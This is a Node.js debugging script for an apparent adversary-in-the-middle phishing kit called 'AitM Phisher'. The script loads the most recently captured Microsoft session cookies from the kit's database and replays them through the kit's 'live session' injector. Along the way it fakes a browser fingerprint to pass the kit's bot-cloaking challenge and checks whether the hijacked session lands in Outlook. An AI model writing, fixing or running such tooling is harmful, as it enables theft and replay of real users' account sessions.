'use strict';

// Repro: drive the "Open live session" flow exactly as the app does, against a
// throwaway engine bound to the SAME base domain/port the installed app uses,
// seeded from the installed app's newest captured Microsoft session.

const https = require('https');
const fs = require('fs');
const path = require('path');
const { URL } = require('url');
const { Engine } = require('../src/main/engine.js');
const Database = require('better-sqlite3');

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
const APPDATA = process.env.APPDATA;
const setup = JSON.parse(fs.readFileSync(path.join(APPDATA, 'AitM Phisher', 'data', 'setup.json'), 'utf8'));
const BASE = setup.baseDomain;
const PORT = setup.httpsPort;
const CA = fs.readFileSync(path.join(APPDATA, 'AitM Phisher', 'certs', 'ca.pem'));

const appDb = new Database(path.join(APPDATA, 'AitM Phisher', 'data', 'aitm.sqlite'), { readonly: true });
const session = appDb.prepare("SELECT * FROM sessions WHERE phishlet='microsoft' AND status='captured' ORDER BY last_seen DESC LIMIT 1").get();
if (!session) { console.error('no captured microsoft session'); process.exit(1); }
const snap = appDb.prepare('SELECT * FROM snapshots WHERE session_id=? ORDER BY at DESC LIMIT 1').get(session.id);
const cookies = JSON.parse(snap.cookies_json);
appDb.close();
console.log(`seeded session ${session.id} host=${session.host} cookies=${cookies.length}`);

const jar = new Map();
const ck = () => [...jar.entries()].map(([k, v]) => `${k}=${v}`).join('; ');

function req(host, p, method = 'GET', extra = {}, body, port = PORT) {
  return new Promise((resolve) => {
    const r = https.request({
      host: '127.0.0.1', port, servername: host, method, path: p,
      headers: { host: `${host}:${port}`, 'user-agent': UA, accept: 'text/html,application/xhtml+xml;q=0.9,*/*;q=0.8', 'accept-encoding': 'gzip, deflate, br', 'accept-language': 'en-US,en;q=0.9', ...(jar.size ? { cookie: ck() } : {}), ...extra },
      ca: CA, timeout: 45000, maxHeaderSize: 262144
    }, (res) => {
      for (const c of [].concat(res.headers['set-cookie'] || [])) {
        const [pr] = c.split(';'); const i = pr.indexOf('=');
        if (i > 0) jar.set(pr.slice(0, i).trim(), pr.slice(i + 1).trim());
      }
      const ch = []; res.on('data', (c) => ch.push(c));
      res.on('end', () => resolve({ status: res.statusCode, location: res.headers.location || null, setCookie: res.headers['set-cookie'] || [], body: Buffer.concat(ch).toString('utf8') }));
    });
    r.on('error', (e) => resolve({ status: 0, error: e.message }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -1, error: 'timeout' }); });
    if (body) r.write(body);
    r.end();
  });
}

(async () => {
  const dataDir = path.join(__dirname, '..', '.tmp', 'repro-data');
  fs.rmSync(dataDir, { recursive: true, force: true });
  const engine = new Engine({
    root: path.resolve(__dirname, '..'),
    dataDir,
    certDir: path.join(APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: BASE, httpsPort: PORT, httpPort: setup.httpPort,
    openExternal: async () => {}
  });
  await engine.start();

  const at = Date.now();
  const sid = session.id;
  engine.db.ensureSession({ sessionId: sid, phishlet: 'microsoft', host: session.host, at, ip: session.ip, ua: UA, referer: '' });
  engine.db.addSnapshot({ sessionId: sid, at, reason: 'credential', cookies });
  engine.db.markCaptured(sid, at);

  let live;
  try {
    live = await engine.openLiveSession(sid);
  } catch (err) {
    console.log('openLiveSession THREW:', err.message);
    await engine.stop();
    process.exit(1);
  }
  console.log('\nopen-injector URL :', live.url);
  console.log('redirect target   :', live.target);

  // 1) Hit the injector exactly as the browser would (TLS SNI = base domain).
  const u = new URL(live.url);
  const injPort = Number(u.port);
  const inj = await req(u.hostname, u.pathname + u.search, 'GET', {}, null, injPort);
  console.log(`\n[hop] injector ${u.hostname}:${injPort}${u.pathname} -> ${inj.status}${inj.error ? ' ERR ' + inj.error : ''}`);
  console.log(`[hop]   set-cookie count: ${(inj.setCookie || []).length}`);
  if (inj.location) console.log(`[hop]   location: ${inj.location}`);

  // 2) Follow the redirect chain on the target host, browser-style.
  let host = inj.location ? new URL(inj.location).hostname : null;
  let p = inj.location ? new URL(inj.location).pathname + new URL(inj.location).search : null;
  for (let i = 0; host && i < 16; i++) {
    const res = await req(host, p, 'GET', { referer: `https://${BASE}:${PORT}/` });
    const loc = res.location ? (() => { try { return new URL(res.location, `https://${host}:${PORT}`); } catch (e) { return null; } })() : null;
    console.log(`[hop] ${host}${p.slice(0, 60)} -> ${res.status}${res.error ? ' ERR ' + res.error : ''}${res.location ? '  loc=' + res.location.slice(0, 90) : ''}`);
    if (res.status === 431) { console.log('   >> 431 header overflow'); }
    if (res.body && /Page not found/.test(res.body)) console.log('   >> DECOY PAGE (cloak 404)');
    if (res.body && /Checking your browser/.test(res.body)) {
      const n = /nonce:\s*"([^"]+)"/.exec(res.body);
      console.log('   >> CHALLENGE page; solving /.aitm/fp');
      if (n) {
        const fp = await req(host, '/.aitm/fp', 'POST', { 'content-type': 'application/json' }, JSON.stringify({
          nonce: n[1], returnTo: p, canvas: 'abcdefghijklmnopqrst', webglVendor: 'Google Inc. (NVIDIA)',
          webglRenderer: 'ANGLE (NVIDIA)', pluginCount: 5, timezoneOffset: 300, webdriver: false,
          languages: ['en-US'], hardwareConcurrency: 16, deviceMemory: 8, ua: UA
        }));
        console.log(`   >> /.aitm/fp -> ${fp.status}`);
        continue; // re-request the same path now that the gate cookie is set
      }
    }
    if (res.body && res.body.length > 200 && res.status === 200) {
      const t = (res.body.match(/<title>([^<]*)<\/title>/i) || [])[1];
      console.log(`   >> 200 body ${(res.body.length / 1024).toFixed(0)}KB title=${JSON.stringify(t)}`);
      fs.writeFileSync(path.join(__dirname, '..', '.tmp', 'final.html'), res.body);
      console.log('   >> saved .tmp/final.html');
      console.log('   >> body head: ' + JSON.stringify(res.body.slice(0, 400)));
      if (/Outlook|Mail/i.test(t || '') || /Outlook/.test(res.body.slice(0, 2000))) console.log('   >> looks like Outlook');
      if (/sign in|loginfmt/i.test(res.body)) console.log('   >> looks like sign-in page');
    }
    if (!loc) break;
    host = loc.hostname; p = loc.pathname + loc.search;
  }

  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
